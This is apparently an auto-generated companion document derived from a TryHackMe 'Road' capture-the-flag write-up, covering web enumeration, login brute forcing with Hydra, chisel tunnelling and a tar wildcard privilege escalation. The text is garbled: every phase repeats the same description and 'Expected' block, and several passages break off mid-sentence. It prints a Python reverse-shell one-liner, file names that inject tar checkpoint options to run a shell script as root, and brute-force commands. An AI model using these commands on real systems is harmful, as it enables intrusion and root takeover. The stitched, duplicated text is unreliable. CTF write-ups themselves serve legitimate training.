# Road

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4EF4B025CF26E9E9`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Road/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Road/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Road room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Road room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Road and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)
- www-data to webdeveloper

## Tools

nmap, gobuster, ffuf, dirb, burpsuite, curl, wget, netcat, socat, python, strings, file, hydra

## Phases

### analysis: HTTP on Port 80

Always enumerate HTTP first, as it has the largest attack vectors. Let's enumerate hidden directories via gobuster: Gobuster: Found interesting directories: /phpmyadmin/, /v2/. In the /v2/ directory, we see that it's redirecting me to a login page: View-Source: In the "View-Source", when we click the "submit" button, we're sending a POST request to logincheck.php. Curl: I tried to brute force it, but no luck. Hydra: In the index.html, I also found a domain for this machine: Let's add this domain

Documented artifact:

      
        
          
        
        Sign in
        
          
            		
				
				Enter any username and password. 
			
            
              
              
              Username
            
            
              
              Password

**Expected:** ┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# gobuster dir -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100 
[...]
/assets               (Status: 301) [Size: 313] [--> http://{target_ip}/assets/]
/index.html           (Status: 200) [Size: 19607]                                
/phpMyAdmin           (Status: 301) [Size: 317] [--> http://{target_ip}/phpMyAdmin/]
/server-status        (Status: 403) [Size: 277]                                      
/v2                   (Status: 301) [Size: 309] [--> http://{target_ip}/v2/]
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/wordlists/rockyou.txt $RHOSTS http-post-form "/v2/admin/logincheck.php:user=^USER^&pass=^PASS^:Incorrect username and/or password" -t 64
[...]
[STATUS] 3231.00 tries/min, 3231 tries in 00:01h, 243851552 to do in 1257:53h, 64 active
[STATUS] 3337.00 tries/min, 10011 tries in 00:03h, 243844772 to do in 1217:54h, 64 active
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# echo "$RHOSTS skycouriers.thm" | tee -a /etc/hosts
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-2

### analysis: HTTP on Port 80 (command 2)

Always enumerate HTTP first, as it has the largest attack vectors. Let's enumerate hidden directories via gobuster: Gobuster: Found interesting directories: /phpmyadmin/, /v2/. In the /v2/ directory, we see that it's redirecting me to a login page: View-Source: In the "View-Source", when we click the "submit" button, we're sending a POST request to logincheck.php. Curl: I tried to brute force it, but no luck. Hydra: In the index.html, I also found a domain for this machine: Let's add this domain

Documented artifact:
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# curl -X POST http://$RHOSTS/v2/admin/logincheck.php -d ""                    
Please fill both the username and password fields!

┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# curl -X POST http://$RHOSTS/v2/admin/logincheck.php -d "user=admin&pass=test" 
Incorrect username and/or password!

**Expected:** ┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# gobuster dir -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100 
[...]
/assets               (Status: 301) [Size: 313] [--> http://{target_ip}/assets/]
/index.html           (Status: 200) [Size: 19607]                                
/phpMyAdmin           (Status: 301) [Size: 317] [--> http://{target_ip}/phpMyAdmin/]
/server-status        (Status: 403) [Size: 277]                                      
/v2                   (Status: 301) [Size: 309] [--> http://{target_ip}/v2/]
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/wordlists/rockyou.txt $RHOSTS http-post-form "/v2/admin/logincheck.php:user=^USER^&pass=^PASS^:Incorrect username and/or password" -t 64
[...]
[STATUS] 3231.00 tries/min, 3231 tries in 00:01h, 243851552 to do in 1257:53h, 64 active
[STATUS] 3337.00 tries/min, 10011 tries in 00:03h, 243844772 to do in 1217:54h, 64 active
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# echo "$RHOSTS skycouriers.thm" | tee -a /etc/hosts
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-2

### analysis: HTTP on Port 80 (command 3)

Always enumerate HTTP first, as it has the largest attack vectors. Let's enumerate hidden directories via gobuster: Gobuster: Found interesting directories: /phpmyadmin/, /v2/. In the /v2/ directory, we see that it's redirecting me to a login page: View-Source: In the "View-Source", when we click the "submit" button, we're sending a POST request to logincheck.php. Curl: I tried to brute force it, but no luck. Hydra: In the index.html, I also found a domain for this machine: Let's add this domain

Documented artifact:

  Current Job Opening
    
      
                  
    
    
  
  
      

           
      Your Name:
      
    
  
  
  
    
      Email id:
      
    
                     
      Phone Number:
      
    
                     
      Address 1:
      
    
                     
      Address 2:
      <input typ

**Expected:** ┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# gobuster dir -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100 
[...]
/assets               (Status: 301) [Size: 313] [--> http://{target_ip}/assets/]
/index.html           (Status: 200) [Size: 19607]                                
/phpMyAdmin           (Status: 301) [Size: 317] [--> http://{target_ip}/phpMyAdmin/]
/server-status        (Status: 403) [Size: 277]                                      
/v2                   (Status: 301) [Size: 309] [--> http://{target_ip}/v2/]
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/wordlists/rockyou.txt $RHOSTS http-post-form "/v2/admin/logincheck.php:user=^USER^&pass=^PASS^:Incorrect username and/or password" -t 64
[...]
[STATUS] 3231.00 tries/min, 3231 tries in 00:01h, 243851552 to do in 1257:53h, 64 active
[STATUS] 3337.00 tries/min, 10011 tries in 00:03h, 243844772 to do in 1217:54h, 64 active
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# echo "$RHOSTS skycouriers.thm" | tee -a /etc/hosts
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-2

### analysis: www-data to webdeveloper

LinPEAS: In the LinPEAS output, we can see 4 ports are opened internally: 33060, 27017, 9000, 3306. We can ignore port 3306(MySQL default port), as we couldn't login to MySQL right now. Now, let's do a dynamic port forwarding to investigate what those ports doing. To do so, I'll use chisel: Transfer chisel to the target machine: Dynamic port forwarding via chisel: Now, we can use proxychains to communicate those ports in the attacker machine. Let's use nmap to scan those ports: Looks like port 2

Documented artifact:
┌──(root💀siunam)-[/opt/chisel]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

www-data@sky:/tmp$ wget http://{target_ip}/chiselx64 -O /tmp/chisel;chmod +x /tmp/chisel

**Expected:** www-data@sky:/tmp$ ./linpeas.sh -q
[...]
╔══════════╣ Active Ports
╚ https://book.hacktricks.xyz/linux-hardening/privilege-escalation#open-ports
tcp   LISTEN 0      70              127.0.0.1:33060        0.0.0.0:*            
tcp   LISTEN 0      511             127.0.0.1:9000         0.0.0.0:*            
tcp   LISTEN 0      4096            127.0.0.1:27017        0.0.0.0:*            
tcp   LISTEN 0      151             127.0.0.1:3306         0.0.0.0:*            
tcp   LISTEN 0      4096        {target_ip}%lo:53           0.0.0.0:*            
tcp   LISTEN 0      128               0.0.0.0:22           0.0.0.0:*            
tcp   LISTEN 0      511                     *:80                 *:*            
tcp   LISTEN 0      128                  [::]:22              [::]:*
[...]
╔══════════╣ MySQL version
mysql  Ver 8.0.25-0ubuntu0.20.04.1 for Linux on x86_64 ((Ubuntu))

═╣ MySQL connection using default root/root ........... No
═╣ MySQL connection using root/toor ................... No
═
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# proxychains nmap -sT -sC -sV -p9000,27017,33060 127.0.0.1
[...]
PORT      STATE SERVICE     VERSION
9000/tcp  open  cslistener?
27017/tcp open  mongodb

### analysis: www-data to webdeveloper (command 2)

LinPEAS: In the LinPEAS output, we can see 4 ports are opened internally: 33060, 27017, 9000, 3306. We can ignore port 3306(MySQL default port), as we couldn't login to MySQL right now. Now, let's do a dynamic port forwarding to investigate what those ports doing. To do so, I'll use chisel: Transfer chisel to the target machine: Dynamic port forwarding via chisel: Now, we can use proxychains to communicate those ports in the attacker machine. Let's use nmap to scan those ports: Looks like port 2

Documented artifact:
┌──(root💀siunam)-[/opt/chisel]
└─# ./chiselx64 server -p 8888 --reverse

www-data@sky:/tmp$ ./chisel client {target_ip}:8888 R:socks

**Expected:** www-data@sky:/tmp$ ./linpeas.sh -q
[...]
╔══════════╣ Active Ports
╚ https://book.hacktricks.xyz/linux-hardening/privilege-escalation#open-ports
tcp   LISTEN 0      70              127.0.0.1:33060        0.0.0.0:*            
tcp   LISTEN 0      511             127.0.0.1:9000         0.0.0.0:*            
tcp   LISTEN 0      4096            127.0.0.1:27017        0.0.0.0:*            
tcp   LISTEN 0      151             127.0.0.1:3306         0.0.0.0:*            
tcp   LISTEN 0      4096        {target_ip}%lo:53           0.0.0.0:*            
tcp   LISTEN 0      128               0.0.0.0:22           0.0.0.0:*            
tcp   LISTEN 0      511                     *:80                 *:*            
tcp   LISTEN 0      128                  [::]:22              [::]:*
[...]
╔══════════╣ MySQL version
mysql  Ver 8.0.25-0ubuntu0.20.04.1 for Linux on x86_64 ((Ubuntu))

═╣ MySQL connection using default root/root ........... No
═╣ MySQL connection using root/toor ................... No
═
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Road]
└─# proxychains nmap -sT -sC -sV -p9000,27017,33060 127.0.0.1
[...]
PORT      STATE SERVICE     VERSION
9000/tcp  open  cslistener?
27017/tcp open  mongodb

### analysis: webdeveloper to root

Sudo Permission: Let's check out what /usr/bin/sky_backup_utility is doing! Note: We can't exploit tar's relative path, as we have secure_path the variable. Nice! It's using tar to backup everything in /var/www/html/ via a wildcard(*) and store it in /root/.backup/, which is exploitable! According to GTFOBins, we can escalate to root via 2 options: --checkpoint=1, --checkpoint-action=exec=/bin/sh. Let's do this! First, create a python reverse shell in /var/www/html/: Ahh, I forgot this directory

Documented artifact:
webdeveloper@sky:/tmp$ sudo -l
Matching Defaults entries for webdeveloper on sky:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    env_keep+=LD_PRELOAD

User webdeveloper may run the following commands on sky:
    (ALL : ALL) NOPASSWD: /usr/bin/sky_backup_utility

**Expected:** webdeveloper@sky:/tmp$ ls -lah /usr/bin/sky_backup_utility
-rwxr-xr-x 1 root root 17K Aug  7  2021 /usr/bin/sky_backup_utility

webdeveloper@sky:/tmp$ strings /usr/bin/sky_backup_utility
[...]
Sky Backup Utility
Now attempting to backup Sky
tar -czvf /root/.backup/sky-backup.tar.gz /var/www/html/*
Backup failed!
Check your permissions!
Backup successful!
[...]
...
webdeveloper@sky:/var/www/html$ cat  revshell.sh
> python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("{target_ip}",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
> EOF
bash: revshell.sh: Permission denied

webdeveloper@sky:/var/www/html$ ls -lah
total 52K
drwxr-xr-x  5 www-data www-data 4.0K Oct 17  2021 .
...
www-data@sky:/var/www/html$ su webdeveloper
Password: 
<REDACTED_SECRET>
...
webdeveloper@sky:/var/www/html$ sudo /usr/bin/sky_backup_utility
Sky Backup Utility
Now attempting to backup Sky
tar: Removing leading `/' from member names
/var/www/html/--checkpoint-action=exec=sh revshell.sh
tar: Removing leading `/' from hard link targets
/var/www/html/--checkpoint=1
[...]
Backup successful!
...
webdeveloper@sky:/var/www/html$ sudo -l
[...]
    env_keep+=LD_PRELOA

### analysis: webdeveloper to root (command 2)

Sudo Permission: Let's check out what /usr/bin/sky_backup_utility is doing! Note: We can't exploit tar's relative path, as we have secure_path the variable. Nice! It's using tar to backup everything in /var/www/html/ via a wildcard(*) and store it in /root/.backup/, which is exploitable! According to GTFOBins, we can escalate to root via 2 options: --checkpoint=1, --checkpoint-action=exec=/bin/sh. Let's do this! First, create a python reverse shell in /var/www/html/: Ahh, I forgot this directory

Documented artifact:
webdeveloper@sky:/var/www/html$ exit

www-data@sky:/var/www/html$ cat  revshell.sh
> python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("{target_ip}",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
> EOF

www-data@sky:/var/www/html$ chmod +x revshell.sh

**Expected:** webdeveloper@sky:/tmp$ ls -lah /usr/bin/sky_backup_utility
-rwxr-xr-x 1 root root 17K Aug  7  2021 /usr/bin/sky_backup_utility

webdeveloper@sky:/tmp$ strings /usr/bin/sky_backup_utility
[...]
Sky Backup Utility
Now attempting to backup Sky
tar -czvf /root/.backup/sky-backup.tar.gz /var/www/html/*
Backup failed!
Check your permissions!
Backup successful!
[...]
...
webdeveloper@sky:/var/www/html$ cat  revshell.sh
> python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("{target_ip}",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
> EOF
bash: revshell.sh: Permission denied

webdeveloper@sky:/var/www/html$ ls -lah
total 52K
drwxr-xr-x  5 www-data www-data 4.0K Oct 17  2021 .
...
www-data@sky:/var/www/html$ su webdeveloper
Password: 
<REDACTED_SECRET>
...
webdeveloper@sky:/var/www/html$ sudo /usr/bin/sky_backup_utility
Sky Backup Utility
Now attempting to backup Sky
tar: Removing leading `/' from member names
/var/www/html/--checkpoint-action=exec=sh revshell.sh
tar: Removing leading `/' from hard link targets
/var/www/html/--checkpoint=1
[...]
Backup successful!
...
webdeveloper@sky:/var/www/html$ sudo -l
[...]
    env_keep+=LD_PRELOA

### analysis: webdeveloper to root (command 3)

Sudo Permission: Let's check out what /usr/bin/sky_backup_utility is doing! Note: We can't exploit tar's relative path, as we have secure_path the variable. Nice! It's using tar to backup everything in /var/www/html/ via a wildcard(*) and store it in /root/.backup/, which is exploitable! According to GTFOBins, we can escalate to root via 2 options: --checkpoint=1, --checkpoint-action=exec=/bin/sh. Let's do this! First, create a python reverse shell in /var/www/html/: Ahh, I forgot this directory

Documented artifact:
www-data@sky:/var/www/html$ echo "" > "--checkpoint=1"
www-data@sky:/var/www/html$ echo "" > "--checkpoint-action=exec=sh revshell.sh"

**Expected:** webdeveloper@sky:/tmp$ ls -lah /usr/bin/sky_backup_utility
-rwxr-xr-x 1 root root 17K Aug  7  2021 /usr/bin/sky_backup_utility

webdeveloper@sky:/tmp$ strings /usr/bin/sky_backup_utility
[...]
Sky Backup Utility
Now attempting to backup Sky
tar -czvf /root/.backup/sky-backup.tar.gz /var/www/html/*
Backup failed!
Check your permissions!
Backup successful!
[...]
...
webdeveloper@sky:/var/www/html$ cat  revshell.sh
> python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("{target_ip}",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
> EOF
bash: revshell.sh: Permission denied

webdeveloper@sky:/var/www/html$ ls -lah
total 52K
drwxr-xr-x  5 www-data www-data 4.0K Oct 17  2021 .
...
www-data@sky:/var/www/html$ su webdeveloper
Password: 
<REDACTED_SECRET>
...
webdeveloper@sky:/var/www/html$ sudo /usr/bin/sky_backup_utility
Sky Backup Utility
Now attempting to backup Sky
tar: Removing leading `/' from member names
/var/www/html/--checkpoint-action=exec=sh revshell.sh
tar: Removing leading `/' from hard link targets
/var/www/html/--checkpoint=1
[...]
Backup successful!
...
webdeveloper@sky:/var/www/html$ sudo -l
[...]
    env_keep+=LD_PRELOA

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Road/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Road/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
